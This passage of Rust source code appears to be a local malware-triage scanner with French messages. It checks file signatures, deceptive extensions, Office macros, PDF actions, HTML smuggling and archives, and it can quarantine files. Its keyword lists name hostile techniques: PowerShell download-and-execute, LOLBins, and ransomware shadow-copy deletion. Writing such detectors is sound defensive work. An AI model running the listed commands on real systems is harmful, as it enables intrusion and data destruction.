//! Download analyser.
//!
//! The scan is entirely local: magic-byte sniffing, filename deception,
//! container inspection (OLE2 macros, PDF actions, HTML smuggling), script
//! heuristics, entropy and an EICAR check. Nothing is uploaded anywhere.
//!
//! This is a static pre-open triage layer. It is not a full anti-virus engine:
//! sophisticated packers and targeted payloads will pass, which is why the
//! optional Microsoft Defender bridge exists and why quarantined files stay
//! non-executable until the user restores them.

use std::fmt;
use std::io::Read;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

/// Only the first 8 MiB are inspected structurally; the SHA-256 covers the whole file.
pub const MAX_ANALYSIS_BYTES: usize = 8 * 1024 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Verdict {
    Clean,
    Caution,
    Dangerous,
    Malicious,
}

impl Verdict {
    pub fn label_fr(self) -> &'static str {
        match self {
            Verdict::Clean => "Sain",
            Verdict::Caution => "Prudence",
            Verdict::Dangerous => "Dangereux",
            Verdict::Malicious => "Malveillant",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Finding {
    pub code: String,
    pub message: String,
    pub weight: i32,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum FileKind {
    Pe,
    Elf,
    MachO,
    Ole,
    Pdf,
    Zip,
    SevenZip,
    Rar,
    Gzip,
    Rtf,
    Html,
    Script,
    Lnk,
    Iso,
    Image,
    Text,
    Unknown,
    Empty,
}

impl FileKind {
    pub fn label_fr(self) -> &'static str {
        match self {
            FileKind::Pe => "Exécutable Windows (PE)",
            FileKind::Elf => "Exécutable Linux (ELF)",
            FileKind::MachO => "Exécutable macOS (Mach-O)",
            FileKind::Ole => "Document Office hérité (OLE2)",
            FileKind::Pdf => "Document PDF",
            FileKind::Zip => "Archive ZIP / Office",
            FileKind::SevenZip => "Archive 7-Zip",
            FileKind::Rar => "Archive RAR",
            FileKind::Gzip => "Archive GZip",
            FileKind::Rtf => "Document RTF",
            FileKind::Html => "Page HTML",
            FileKind::Script => "Script",
            FileKind::Lnk => "Raccourci Windows (.lnk)",
            FileKind::Iso => "Image disque (ISO)",
            FileKind::Image => "Image",
            FileKind::Text => "Texte",
            FileKind::Unknown => "Type inconnu",
            FileKind::Empty => "Fichier vide",
        }
    }
}

impl fmt::Display for FileKind {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.label_fr())
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScanReport {
    pub file_name: String,
    pub size: u64,
    pub sha256: String,
    pub kind: FileKind,
    pub magic: String,
    pub verdict: Verdict,
    pub score: u32,
    pub findings: Vec<Finding>,
    pub embedded_urls: Vec<String>,
}

impl ScanReport {
    pub fn is_risky(&self) -> bool {
        self.verdict != Verdict::Clean
    }
}

// Harmless industry-standard EICAR test pattern, split so the signature is
// assembled at runtime and never sits whole in any static buffer.
const EICAR_PARTS: [&str; 3] = [
    "X5O!P%@AP[4\\PZX54(P^)7CC)7}$",
    "EICAR-STANDARD-ANTIVIRUS-",
    "TEST-FILE!$H+H*",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ExtFamily {
    Executable,
    Script,
    Document,
    Archive,
    Image,
    Text,
    Other,
}

fn extension_of(name: &str) -> Option<String> {
    let base = name.rsplit(['/', '\\']).next().unwrap_or(name);
    let lower = base.to_ascii_lowercase();
    lower.rsplit_once('.').map(|(_, ext)| ext.to_string())
}

fn ext_family(ext: &str) -> ExtFamily {
    match ext {
        "exe" | "com" | "scr" | "pif" | "cpl" | "dll" | "sys" | "msi" | "msp" | "msc" | "bat" | "cmd" | "ps1"
        | "psm1" | "vbs" | "vbe" | "js" | "jse" | "wsf" | "wsh" | "hta" | "reg" | "jar" | "lnk" | "iso" | "img"
        | "vhd" | "vhdx" | "appref-ms" => ExtFamily::Executable,
        "sh" | "bash" | "py" | "pl" | "rb" | "php" => ExtFamily::Script,
        "pdf" | "doc" | "docx" | "docm" | "dotm" | "xls" | "xlsx" | "xlsm" | "xlsb" | "xltm" | "ppt" | "pptx"
        | "pptm" | "rtf" | "odt" | "ods" | "odp" => ExtFamily::Document,
        "zip" | "rar" | "7z" | "gz" | "tgz" | "bz2" | "xz" | "tar" | "cab" | "ace" | "arj" | "lzh" => ExtFamily::Archive,
        "png" | "jpg" | "jpeg" | "gif" | "webp" | "bmp" | "svg" | "ico" | "tif" | "tiff" | "mp3" | "mp4" | "mkv"
        | "avi" | "mov" | "wav" | "flac" | "webm" => ExtFamily::Image,
        "txt" | "md" | "csv" | "tsv" | "log" | "json" | "xml" | "ini" | "cfg" | "yml" | "yaml" => ExtFamily::Text,
        _ => ExtFamily::Other,
    }
}

fn family_compatible(family: ExtFamily, kind: FileKind) -> bool {
    match family {
        ExtFamily::Executable => matches!(kind, FileKind::Pe | FileKind::Elf | FileKind::MachO | FileKind::Script | FileKind::Lnk | FileKind::Iso | FileKind::Zip | FileKind::Empty),
        ExtFamily::Script => matches!(kind, FileKind::Text | FileKind::Script | FileKind::Unknown | FileKind::Empty),
        ExtFamily::Document => matches!(kind, FileKind::Pdf | FileKind::Ole | FileKind::Zip | FileKind::Rtf | FileKind::Text | FileKind::Html | FileKind::Unknown | FileKind::Empty),
        ExtFamily::Archive => matches!(kind, FileKind::Zip | FileKind::SevenZip | FileKind::Rar | FileKind::Gzip | FileKind::Iso | FileKind::Ole | FileKind::Pe | FileKind::Text | FileKind::Unknown | FileKind::Empty),
        ExtFamily::Image => matches!(kind, FileKind::Image | FileKind::Zip | FileKind::Text | FileKind::Unknown | FileKind::Empty | FileKind::Html),
        ExtFamily::Text => matches!(kind, FileKind::Text | FileKind::Script | FileKind::Html | FileKind::Unknown | FileKind::Empty),
        ExtFamily::Other => true,
    }
}

fn sniff(bytes: &[u8]) -> (FileKind, &'static str) {
    if bytes.is_empty() {
        return (FileKind::Empty, "vide");
    }
    let starts = |sig: &[u8]| bytes.starts_with(sig);
    if starts(b"MZ") {
        // Distinguish real PE from text that merely begins with "MZ".
        if bytes.len() >= 0x40 {
            let e_lfanew = u32::from_le_bytes([bytes[0x3C], bytes[0x3D], bytes[0x3E], bytes[0x3F]]) as usize;
            if e_lfanew + 4 <= bytes.len() && &bytes[e_lfanew..e_lfanew + 4] == b"PE\0\0" {
                return (FileKind::Pe, "PE exécutable Windows");
            }
        }
        return (FileKind::Unknown, "préfixe MZ sans en-tête PE");
    }
    if starts(b"\x7fELF") {
        return (FileKind::Elf, "ELF");
    }
    if starts(&[0xFE, 0xED, 0xFA, 0xCE])
        || starts(&[0xFE, 0xED, 0xFA, 0xCF])
        || starts(&[0xCE, 0xFA, 0xED, 0xFE])
        || starts(&[0xCF, 0xFA, 0xED, 0xFE])
        || starts(&[0xCA, 0xFE, 0xBA, 0xBE])
    {
        return (FileKind::MachO, "Mach-O");
    }
    if starts(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]) {
        return (FileKind::Ole, "document OLE2");
    }
    if starts(b"%PDF-") {
        return (FileKind::Pdf, "PDF");
    }
    if starts(b"PK\x03\x04") || starts(b"PK\x05\x06") || starts(b"PK\x07\x08") {
        return (FileKind::Zip, "archive ZIP");
    }
    if starts(b"7z\xBC\xAF\x27\x1C") {
        return (FileKind::SevenZip, "archive 7z");
    }
    if starts(b"Rar!\x1A\x07") {
        return (FileKind::Rar, "archive RAR");
    }
    if starts(&[0x1F, 0x8B]) {
        return (FileKind::Gzip, "archive GZip");
    }
    if starts(b"{\\rtf") {
        return (FileKind::Rtf, "RTF");
    }
    if starts(&[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00]) {
        return (FileKind::Lnk, "raccourci Windows");
    }
    if starts(b"\x89PNG\r\n\x1A\n") || starts(&[0xFF, 0xD8, 0xFF]) || starts(b"GIF87a") || starts(b"GIF89a") || starts(b"RIFF") && bytes.len() > 12 && &bytes[8..12] == b"WEBP" {
        return (FileKind::Image, "image");
    }
    // ISO 9660 volume descriptor at offset 0x8001.
    if bytes.len() > 0x8006 && &bytes[0x8001..0x8005] == b"CD001" {
        return (FileKind::Iso, "image ISO 9660");
    }

    let head = &bytes[..bytes.len().min(4096)];
    let text = String::from_utf8_lossy(head);
    let trimmed = text.trim_start_matches('\u{feff}').trim_start();
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with("<!doctype html") || lower.starts_with("<html") || lower.starts_with("<head") || lower.starts_with("<script") || lower.starts_with("<svg") && lower.contains("<script") {
        return (FileKind::Html, "HTML");
    }
    if starts(b"#!") || lower.starts_with("powershell") || lower.starts_with("cmd ") || lower.starts_with("wscript") || lower.starts_with("cscript") || lower.starts_with("@echo") {
        return (FileKind::Script, "script");
    }
    if looks_like_text(bytes) {
        return (FileKind::Text, "texte");
    }
    (FileKind::Unknown, "binaire non identifié")
}

fn looks_like_text(bytes: &[u8]) -> bool {
    let sample = &bytes[..bytes.len().min(8192)];
    if sample.is_empty() {
        return false;
    }
    // UTF-16 BOM.
    if sample.starts_with(&[0xFF, 0xFE]) || sample.starts_with(&[0xFE, 0xFF]) {
        return true;
    }
    let mut control = 0usize;
    for &b in sample {
        if b == 0 {
            return false;
        }
        if b < 0x09 || (0x0E..0x20).contains(&b) {
            control += 1;
        }
    }
    control * 100 / sample.len() < 2
}

/// Compute the Shannon entropy (bits per byte) of a buffer.
pub fn entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut h = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            h -= p * p.log2();
        }
    }
    h
}

fn push(report: &mut ScanReport, code: &str, message: impl Into<String>, weight: i32) {
    if report.findings.iter().any(|f| f.code == code) {
        return;
    }
    report.findings.push(Finding {
        code: code.to_string(),
        message: message.into(),
        weight,
    });
}

fn contains_ascii(haystack: &[u8], needle: &str) -> bool {
    let n = needle.as_bytes();
    !n.is_empty() && haystack.windows(n.len()).any(|w| w.eq_ignore_ascii_case(n))
}

fn count_ascii(haystack: &[u8], needle: &str) -> usize {
    let n = needle.as_bytes();
    if n.is_empty() || haystack.len() < n.len() {
        return 0;
    }
    haystack.windows(n.len()).filter(|w| w.eq_ignore_ascii_case(n)).count()
}

/// Score a buffer that is already in memory under the given file name.
pub fn scan_bytes(file_name: &str, bytes: &[u8]) -> ScanReport {
    let hash = Sha256::digest(bytes);
    let sha256: String = hash.iter().map(|b| format!("{b:02x}")).collect();
    let (kind, magic) = sniff(bytes);
    let mut report = ScanReport {
        file_name: file_name.to_string(),
        size: bytes.len() as u64,
        sha256,
        kind,
        magic: magic.to_string(),
        verdict: Verdict::Clean,
        score: 0,
        findings: Vec::new(),
        embedded_urls: Vec::new(),
    };

    // EICAR: the industry-standard anti-malware test file (not malware).
    let eicar = EICAR_PARTS.concat();
    if contains_ascii(bytes, &eicar) {
        push(&mut report, "eicar", "Signature de test EICAR détectée", 200);
        finalize(&mut report);
        return report;
    }

    // --- Filename deception ------------------------------------------------
    if file_name.contains('\u{202E}') || file_name.contains('\u{202D}') || file_name.contains('\u{2066}') {
        push(&mut report, "nom-rlo", "Le nom contient un caractère d'inversion d'affichage (RLO) qui masque la vraie extension", 60);
    }
    let base = file_name.rsplit(['/', '\\']).next().unwrap_or(file_name);
    let lower_name = base.to_ascii_lowercase();
    let parts: Vec<&str> = lower_name.split('.').collect();
    let ext = extension_of(base).unwrap_or_default();
    if parts.len() >= 3 && ext_family(&ext) == ExtFamily::Executable {
        // « facture.pdf.exe » : extension de document suivie d'une extension exécutable.
        for part in parts.iter().take(parts.len() - 1).skip(1) {
            if matches!(ext_family(part), ExtFamily::Document | ExtFamily::Image | ExtFamily::Archive | ExtFamily::Other) {
                push(
                    &mut report,
                    "double-extension",
                    format!("Double extension trompeuse « .{part}.{ext} » : le fichier s'ouvrira comme un exécutable ou un script"),
                    55,
                );
                break;
            }
        }
    }
    if matches!(ext.as_str(), "scr" | "pif" | "hta" | "cpl" | "msc" | "appref-ms" | "vbe" | "vbs" | "wsf" | "jse" | "lnk" | "reg") {
        push(&mut report, "ext-a-risque", format!("Extension « .{ext} » fréquemment utilisée pour masquer un programme ou un script"), 18);
    }
    if base.chars().count() > 120 {
        push(&mut report, "nom-long", "Nom de fichier anormalement long", 5);
    }

    // --- Extension vs real content ----------------------------------------
    let family = ext_family(&ext);
    if !family_compatible(family, kind) && kind != FileKind::Empty {
        // OLE carrying a macro-enabled document is covered by the macro checks.
        let weight = match kind {
            FileKind::Pe | FileKind::Elf | FileKind::MachO | FileKind::Lnk | FileKind::Script => 50,
            FileKind::Zip | FileKind::Ole => 20,
            _ => 22,
        };
        push(
            &mut report,
            "extension-trompeuse",
            format!("Le contenu réel ({}) ne correspond pas à l'extension « .{ext} »", kind.label_fr()),
            weight,
        );
    }

    // --- Kind-specific inspection -----------------------------------------
    match kind {
        FileKind::Pe => inspect_pe(&mut report, bytes),
        FileKind::Ole => inspect_ole(&mut report, bytes, &ext),
        FileKind::Pdf => inspect_pdf(&mut report, bytes),
        FileKind::Html => inspect_html(&mut report, bytes),
        FileKind::Rtf => inspect_rtf(&mut report, bytes),
        FileKind::Script | FileKind::Text | FileKind::Lnk | FileKind::Unknown => inspect_scripts(&mut report, bytes, kind),
        FileKind::Zip => inspect_zip_listing(&mut report, bytes),
        FileKind::Elf | FileKind::MachO => {
            push(&mut report, "executable-natif", format!("Programme exécutable natif : {}", kind.label_fr()), 22);
        }
        FileKind::Iso => {
            push(&mut report, "image-disque", "Image disque pouvant contenir un exécutable ou contourner les protections Mark-of-the-Web", 14);
        }
        _ => {}
    }

    collect_urls(&mut report, bytes);

    // High entropy + not a known compressed format.
    let compressed = matches!(kind, FileKind::Zip | FileKind::SevenZip | FileKind::Rar | FileKind::Gzip | FileKind::Image | FileKind::Empty);
    if !compressed && bytes.len() >= 4096 {
        let h = entropy(&bytes[..bytes.len().min(256 * 1024)]);
        if h > 7.85 && !matches!(kind, FileKind::Pdf | FileKind::Ole) {
            push(&mut report, "entropie", "Contenu sans structure apparente à très forte entropie (chiffré ou paqueté)", 12);
        }
    }

    finalize(&mut report);
    report
}

fn inspect_pe(report: &mut ScanReport, bytes: &[u8]) {
    push(report, "executable-windows", "Programme exécutable Windows : ne l'ouvrez que s'il provient d'une source de confiance", 22);
    if bytes.len() < 0x40 {
        return;
    }
    let e_lfanew = u32::from_le_bytes([bytes[0x3C], bytes[0x3D], bytes[0x3E], bytes[0x3F]]) as usize;
    let pe = e_lfanew;
    if pe + 24 > bytes.len() {
        return;
    }
    let machine = u16::from_le_bytes([bytes[pe + 4], bytes[pe + 5]]);
    let sections = u16::from_le_bytes([bytes[pe + 6], bytes[pe + 7]]) as usize;
    let characteristics = u16::from_le_bytes([bytes[pe + 22], bytes[pe + 23]]);
    let opt = pe + 24;
    let opt_magic = if opt + 2 <= bytes.len() {
        u16::from_le_bytes([bytes[opt], bytes[opt + 1]])
    } else {
        0
    };
    let is_dll = characteristics & 0x2000 != 0;
    if is_dll {
        push(report, "pe-dll", "Bibliothèque DLL (souvent chargée par un script ou un installeur)", 8);
    }
    // Authenticode certificate table = data directory #4; its file offset/length
    // are non-zero for signed images.
    let dir_off = if opt_magic == 0x20B { opt + 112 } else { opt + 96 };
    let mut signed = false;
    if dir_off + 8 <= bytes.len() && sections < 96 {
        let cert_size = u32::from_le_bytes([bytes[dir_off + 4], bytes[dir_off + 5], bytes[dir_off + 6], bytes[dir_off + 7]]);
        signed = cert_size > 0;
    }
    if !signed {
        push(report, "pe-non-signee", "Exécutable sans signature numérique Authenticode", 14);
    }
    let _ = machine;
    // Packed PE: look for high entropy in the whole image sample.
    if bytes.len() > 64 * 1024 {
        let h = entropy(&bytes[..bytes.len().min(512 * 1024)]);
        if h > 7.5 {
            push(report, "pe-paquete", "Exécutable compacté/chiffré (scan des chaînes peu fiable)", 10);
        }
    }
    if contains_ascii(bytes, "UPX!") {
        push(report, "pe-upx", "Exécutable compressé avec UPX", 12);
    }
    // Import hints: PowerShell / WSH usage from a PE is suspicious.
    let suspicious_imports = ["powershell.exe", "wscript.exe", "cscript.exe", "mshta.exe", "cmd.exe /c", "vssadmin", "bcdedit"];
    for s in suspicious_imports {
        if contains_ascii(bytes, s) {
            push(report, "pe-chaine-suspecte", format!("Contient une référence suspecte : {s}"), 14);
            break;
        }
    }
}

fn inspect_ole(report: &mut ScanReport, bytes: &[u8], ext: &str) {
    let macro_markers = ["_VBA_PROJECT", "VBA", "Macros", "AutoOpen", "Auto_Open", "Workbook_Open", "Document_Open", "AutoExec"];
    let has_macro = macro_markers.iter().any(|m| count_ascii(bytes, m) > 0);
    let encrypted = contains_ascii(bytes, "EncryptedPackage") || contains_ascii(bytes, "EncryptionInfo");
    if has_macro {
        push(report, "macro-vba", "Document Office avec macros VBA : l'exécution de macros peut lancer n'importe quel programme", 48);
    } else if ext != "msi" && ext != "msp" && ext != "doc" && ext != "xls" && ext != "ppt" && ext != "msg" && ext != "eml" && ext != "vsd" {
        // OLE2 container without the expected legacy office extensions.
        if matches!(ext, "docx" | "xlsx" | "pptx") {
            push(report, "ole-deguise", "Fichier OLE2 renommé en format Office moderne (le vrai .docx/.xlsx est une archive ZIP)", 42);
        } else if !matches!(ext, "docm" | "xlsm" | "pptm" | "dotm" | "xltm" | "potm") {
            push(report, "ole-inattendu", "Document OLE2 dont l'extension n'est pas un format bureautique classique", 20);
        }
    }
    if ext == "docm" || ext == "xlsm" || ext == "pptm" || ext == "xlsb" || ext == "dotm" {
        push(report, "macro-activee", "Format Office prenant en charge les macros", 18);
    }
    if encrypted {
        push(report, "ole-chiffre", "Conteneur chiffré : le contenu ne peut pas être inspecté", 10);
    }
}

fn inspect_pdf(report: &mut ScanReport, bytes: &[u8]) {
    if contains_ascii(bytes, "/JavaScript") || contains_ascii(bytes, "/JS") {
        push(report, "pdf-javascript", "PDF contenant du JavaScript", 26);
    }
    if contains_ascii(bytes, "/Launch") {
        push(report, "pdf-lancement", "PDF tentant de lancer un programme externe (/Launch)", 55);
    }
    if contains_ascii(bytes, "/OpenAction") || contains_ascii(bytes, "/AA") {
        push(report, "pdf-action-auto", "Action automatique déclenchée à l'ouverture du PDF", 14);
    }
    if contains_ascii(bytes, "/EmbeddedFile") {
        push(report, "pdf-pj", "PDF contenant des fichiers embarqués", 14);
    }
    if contains_ascii(bytes, "/RichMedia") || contains_ascii(bytes, "/XFA") {
        push(report, "pdf-actif", "Contenu actif (Flash/XFA) dans le PDF", 10);
    }
    if contains_ascii(bytes, "/Encrypt") && (contains_ascii(bytes, "/JavaScript") || contains_ascii(bytes, "/OpenAction")) {
        push(report, "pdf-chiffre-actif", "PDF chiffré combinant actions actives (technique d'évasion courante)", 20);
    }
}

fn inspect_html(report: &mut ScanReport, bytes: &[u8]) {
    let has_script = contains_ascii(bytes, "<script");
    if has_script {
        push(report, "html-script", "Page HTML contenant du script", 10);
    }
    // HTML smuggling: large base64 payload + download/Blob machinery.
    let base64_long = bytes.windows(256).any(|w| w.iter().filter(|b| b.is_ascii_alphanumeric() || **b == b'+' || **b == b'/' || **b == b'=').count() >= 240);
    let downloader = contains_ascii(bytes, "atob(") || contains_ascii(bytes, "Blob(") || contains_ascii(bytes, "msSaveBlob") || contains_ascii(bytes, "createObjectURL") || contains_ascii(bytes, "download=");
    if bytes.len() > 4096 && base64_long && downloader {
        push(report, "html-smuggling", "Page HTML embarquant une charge base64 et un mécanisme de téléchargement (HTML smuggling)", 58);
    }
    if contains_ascii(bytes, "ActiveXObject") || contains_ascii(bytes, "WScript.Shell") {
        push(report, "html-activex", "Page HTML tentant d'instancier des objets système (ActiveX / WSH)", 30);
    }
}

fn inspect_rtf(report: &mut ScanReport, bytes: &[u8]) {
    if contains_ascii(bytes, "\\objdata") || contains_ascii(bytes, "\\objupdate") || contains_ascii(bytes, "\\objautlink") {
        push(report, "rtf-objet", "Document RTF contenant un objet incorporé (vecteur d'exécution classique)", 46);
    }
}

fn inspect_scripts(report: &mut ScanReport, bytes: &[u8], kind: FileKind) {
    let sample_len = bytes.len().min(512 * 1024);
    let sample = &bytes[..sample_len];
    // Text may be UTF-16 (PowerShell -enc output); inspect both UTF-8 lossy and
    // a simple UTF-16LE decode so keywords are found either way.
    let text = String::from_utf8_lossy(sample).to_string();
    let utf16 = decode_utf16le(sample);
    let probe = format!("{text}\n{utf16}").to_ascii_lowercase();

    let groups: &[(&str, &str, &[&str], i32)] = &[
        ("ps-encode", "Commande PowerShell encodée (base64) : technique d'obfuscation typique", &["-enc ", "-enc ", "-encodedcommand", "frombase64string"], 34),
        ("ps-telecharge", "Script téléchargeant et exécutant du code distant", &["downloadstring", "downloadfile", "invoke-webrequest", "start-bitstransfer", "invoke-restmethod", "webclient"], 26),
        ("ps-iex", "Exécution dynamique de code (Invoke-Expression / IEX / eval)", &["invoke-expression", "iex(", "iex ", "eval(", "exec("], 18),
        ("exec-shell", "Script instanciant un shell ou un objet système", &["wscript.shell", "shell.application", "activexobject", "createobject(", "start-process", "cmd.exe", "powershell.exe"], 20),
        ("lolbin", "Utilise des binaires Windows détournés (LOLBins)", &["certutil ", "bitsadmin ", "mshta ", "regsvr32 ", "rundll32 ", "wmic process", "schtasks "], 22),
        ("ransom", "Comportement associé aux rançongiciels (suppression des clichés, désactivation des protections)", &["vssadmin delete", "shadowcopy delete", "bcdedit /set", "disableantispyware", "set-mppreference -disable", "wbadmin delete"], 55),
        ("persist", "Mécanisme de persistance ou d'exécution automatique", &["currentversion\\run", "currentversion/run", "startup", "schtasks /create", "new-scheduledtask", "crontab"], 18),
        ("crypto-miner", "Références à un mineur de cryptomonnaie", &["stratum+tcp", "xmrig", "coinhive", "cryptonight", "minergate"], 40),
    ];
    let mut hits = 0usize;
    for (code, message, needles, weight) in groups {
        if needles.iter().any(|n| probe.contains(n)) {
            push(report, code, *message, *weight);
            hits += 1;
        }
    }
    if kind == FileKind::Lnk {
        push(report, "raccourci-lnk", "Raccourci Windows : vérifiez sa cible avant de l'ouvrir", 12);
        if contains_ascii(bytes, "powershell") || contains_ascii(bytes, "cmd.exe") || contains_ascii(bytes, "wscript") || contains_ascii(bytes, "mshta") {
            push(report, "lnk-commande", "Le raccourci lance un interpréteur de commandes", 40);
        }
    }
    // Very long single line + many escapes is typical of obfuscated script.
    let longest_line = text.lines().map(|l| l.len()).max().unwrap_or(0);
    if kind != FileKind::Lnk && longest_line > 4000 && hits >= 2 {
        push(report, "script-obfusque", "Ligne anormalement longue et caractérisée comme obfusquée", 12);
    }
}

fn decode_utf16le(sample: &[u8]) -> String {
    // Only decode if a meaningful share of bytes at odd offsets is zero.
    let pairs = sample.len() / 2;
    if pairs < 16 {
        return String::new();
    }
    let zeros = sample.chunks_exact(2).filter(|c| c[1] == 0 && c[0] >= 0x20).count();
    if zeros * 100 / pairs < 40 {
        return String::new();
    }
    sample
        .chunks_exact(2)
        .map(|c| char::from_u32(u16::from_le_bytes([c[0], c[1]]) as u32).unwrap_or(' '))
        .collect()
}

fn inspect_zip_listing(report: &mut ScanReport, bytes: &[u8]) {
    // Central-directory / local file names are plain ASCII/UTF-8 in the archive.
    let sample = &bytes[..bytes.len().min(512 * 1024)];
    let mut names: Vec<String> = Vec::new();
    // Local file headers are 30 bytes before the name (length at offset 26);
    // central-directory headers are 46 bytes (length at offset 28).
    for (sig, name_len_off, header_len) in [
        (b"PK\x03\x04".as_slice(), 26usize, 30usize),
        (b"PK\x01\x02".as_slice(), 28usize, 46usize),
    ] {
        let mut i = 0usize;
        while i + header_len <= sample.len() {
            if &sample[i..i + 4] == sig {
                let len = u16::from_le_bytes([sample[i + name_len_off], sample[i + name_len_off + 1]]) as usize;
                let start = i + header_len;
                if len > 0 && len < 256 && start + len <= sample.len() {
                    let name = String::from_utf8_lossy(&sample[start..start + len]).to_string();
                    if !names.contains(&name) {
                        names.push(name);
                    }
                    i = start + len;
                    continue;
                }
            }
            i += 1;
        }
    }
    let exe_inside = names.iter().any(|n| matches!(extension_of(n).as_deref(), Some("exe" | "scr" | "pif" | "bat" | "cmd" | "ps1" | "vbs" | "js" | "jse" | "wsf" | "hta" | "lnk" | "msi" | "com" | "cpl" | "reg" | "vbe" | "jar")));
    let has_office = names.iter().any(|n| matches!(extension_of(n).as_deref(), Some("docm" | "xlsm" | "pptm" | "dotm" | "xlsb")));
    let has_doc = names.iter().any(|n| matches!(extension_of(n).as_deref(), Some("doc" | "docx" | "xls" | "xlsx" | "pdf" | "jpg" | "jpeg" | "png" | "txt" | "mp3" | "mp4")));
    if exe_inside && has_doc && names.len() >= 2 {
        push(report, "archive-executable-deguise", "Archive contenant à la fois un document leurre et un exécutable/script", 34);
    } else if exe_inside {
        push(report, "archive-executable", "Archive contenant un exécutable ou un script", 18);
    }
    if has_office {
        push(report, "archive-macro", "Archive contenant un document Office à macros", 16);
    }
    // Path traversal attempt.
    if names.iter().any(|n| n.contains("../") || n.contains("..\\") || n.starts_with('/') || (n.len() > 2 && n.as_bytes()[1] == b':')) {
        push(report, "archive-traversee", "Archive contenant des chemins absolus ou remontants (zip slip)", 30);
    }
}

fn collect_urls(report: &mut ScanReport, bytes: &[u8]) {
    let sample = &bytes[..bytes.len().min(512 * 1024)];
    let text = String::from_utf8_lossy(sample);
    let lower = text.to_ascii_lowercase();
    let mut from = 0usize;
    while let Some(rel) = lower[from..].find("http://").or_else(|| lower[from..].find("https://")) {
        let start = from + rel;
        let rest = &text[start..];
        let end = rest.find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | ')' | ']' | '}' | '\\')).unwrap_or(rest.len()).min(200);
        let url = rest[..end].trim_end_matches(['.', ',', ';', ':']).to_string();
        if url.len() > 10 && !report.embedded_urls.contains(&url) && report.embedded_urls.len() < 8 {
            report.embedded_urls.push(url);
        }
        from = start + end.max(8);
        if from >= lower.len() {
            break;
        }
    }
}

fn finalize(report: &mut ScanReport) {
    let total: i32 = report.findings.iter().map(|f| f.weight).sum();
    report.score = total.clamp(0, 100) as u32;
    report.verdict = if total >= 80 {
        Verdict::Malicious
    } else if total >= 50 {
        Verdict::Dangerous
    } else if total >= 20 {
        Verdict::Caution
    } else {
        Verdict::Clean
    };
}

/// Analyse a file on disk. The SHA-256 covers the entire file; structural
/// inspection only reads the first [`MAX_ANALYSIS_BYTES`] to keep memory flat.
pub fn scan_file(path: &Path) -> Result<ScanReport, String> {
    let meta = std::fs::metadata(path).map_err(|e| format!("{}: {e}", path.display()))?;
    if !meta.is_file() {
        return Err(format!("{} n'est pas un fichier", path.display()));
    }
    if meta.len() > 4 * 1024 * 1024 * 1024 {
        return Err("fichier trop volumineux pour l'analyse (4 Gio maximum)".into());
    }
    let mut file = std::fs::File::open(path).map_err(|e| format!("{}: {e}", path.display()))?;
    let mut buf = [0u8; 64 * 1024];
    let mut hasher = Sha256::new();
    let mut head: Vec<u8> = Vec::new();
    let mut total: u64 = 0;
    loop {
        let n = file.read(&mut buf).map_err(|e| format!("{}: {e}", path.display()))?;
        if n == 0 {
            break;
        }
        total += n as u64;
        hasher.update(&buf[..n]);
        if head.len() < MAX_ANALYSIS_BYTES {
            let take = n.min(MAX_ANALYSIS_BYTES - head.len());
            head.extend_from_slice(&buf[..take]);
        }
    }
    let name = path.file_name().map(|s| s.to_string_lossy().to_string()).unwrap_or_default();
    let mut report = scan_bytes(&name, &head);
    report.size = total;
    let sha256: String = hasher.finalize().iter().map(|b| format!("{b:02x}")).collect();
    report.sha256 = sha256;
    Ok(report)
}

// ─────────────────────────────── Quarantine ───────────────────────────────

/// Move a file into the quarantine directory under its SHA-256 name, mark it
/// read-only and leave a JSON report next to it. Returns the new path.
pub fn quarantine_file(path: &Path, quarantine_dir: &Path, report: &ScanReport) -> Result<PathBuf, String> {
    std::fs::create_dir_all(quarantine_dir).map_err(|e| format!("{}: {e}", quarantine_dir.display()))?;
    let target = quarantine_dir.join(format!("{}.quarantine", report.sha256));
    if target.exists() {
        // Already quarantined earlier; just remove the duplicate download.
        std::fs::remove_file(path).map_err(|e| format!("{}: {e}", path.display()))?;
    } else {
        move_file(path, &target)?;
        if let Ok(meta) = std::fs::metadata(&target) {
            let mut perms = meta.permissions();
            perms.set_readonly(true);
            let _ = std::fs::set_permissions(&target, perms);
        }
    }
    let sidecar = quarantine_dir.join(format!("{}.json", report.sha256));
    let mut stored = report.clone();
    stored.file_name = path.file_name().map(|s| s.to_string_lossy().to_string()).unwrap_or_default();
    if let Ok(json) = serde_json::to_string_pretty(&stored) {
        let _ = std::fs::write(&sidecar, json);
    }
    Ok(target)
}

/// Restore a quarantined file to `destination`, clearing the read-only flag.
pub fn restore_quarantined(quarantined: &Path, destination: &Path) -> Result<(), String> {
    if !quarantined.is_file() {
        return Err(format!("{} introuvable dans la quarantaine", quarantined.display()));
    }
    if let Ok(meta) = std::fs::metadata(quarantined) {
        let mut perms = meta.permissions();
        #[allow(clippy::permissions_set_readonly_false)]
        perms.set_readonly(false);
        let _ = std::fs::set_permissions(quarantined, perms);
    }
    move_file(quarantined, destination)
}

fn move_file(from: &Path, to: &Path) -> Result<(), String> {
    if let Some(parent) = to.parent() {
        if !parent.as_os_str().is_empty() {
            std::fs::create_dir_all(parent).map_err(|e| format!("{}: {e}", parent.display()))?;
        }
    }
    match std::fs::rename(from, to) {
        Ok(()) => Ok(()),
        Err(_) => {
            // Cross-volume move or lock: copy then delete the source.
